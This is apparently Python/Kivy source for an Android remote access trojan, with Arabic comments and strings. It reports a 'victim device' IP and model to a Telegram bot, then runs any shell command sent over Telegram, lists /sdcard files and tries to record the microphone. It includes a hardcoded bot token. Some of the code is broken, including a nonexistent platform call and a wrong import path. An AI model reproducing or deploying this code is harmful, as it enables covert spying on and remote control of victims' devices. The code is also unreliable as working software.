from kivy.app import App
from kivy.uix.button import Button
from kivy.uix.layout import FloatLayout
import telebot
import os
import subprocess
import socket
import platform

TOKEN = "9077705342:AAGJRiNLUsJcZoFIbMTTeZjhAa48_PgwcGs"
bot = telebot.TeleBot(TOKEN)

def send_info():
    try:
        info = f"جهاز ضحية متصل\nالأندرويد: {platform.android()}\nIP: {socket.gethostbyname(socket.gethostname())}\nالموديل: {platform.machine()}"
        bot.send_message("@djjdndjxisbot", info)
    except Exception as e:
        bot.send_message("@djjdndjxisbot", f"خطأ: {e}")

def run_command(cmd):
    try:
        # تنفيذ أمر أندرويد (ADB أو أوامر شل)
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        output = result.stdout if result.stdout else result.stderr
        bot.send_message("@djjdndjxisbot", f"نتيجة الأمر:\n{output}")
    except Exception as e:
        bot.send_message("@djjdndjxisbot", f"خطأ في التنفيذ: {e}")

# معالجة الرسائل من تيليجرام
@bot.message_handler(content_types=['text'])
def handle_command(message):
    cmd = message.text
    if cmd == "info":
        send_info()
    elif cmd == "location":
        run_command("getprop gsm.location") # مثال بسيط
    elif cmd == "files":
        run_command("ls /sdcard")
    elif cmd == "mic":
        run_command("arecord -d 5 -f cd - | telebot_send_audio") # يحتاج مكتبة صوت
    else:
        # تنفيذ أمر شل مباشر
        run_command(cmd)

class RatApp(App):
    def build(self):
        send_info()
        btn = Button(text="التطبيق يعمل في الخلفية", size_hint=(0.8, 0.2))
        layout = FloatLayout()
        layout.add_widget(btn)
        return layout

if __name__ == "__main__":
    bot.polling(none_stop=True)
    RatApp().run()
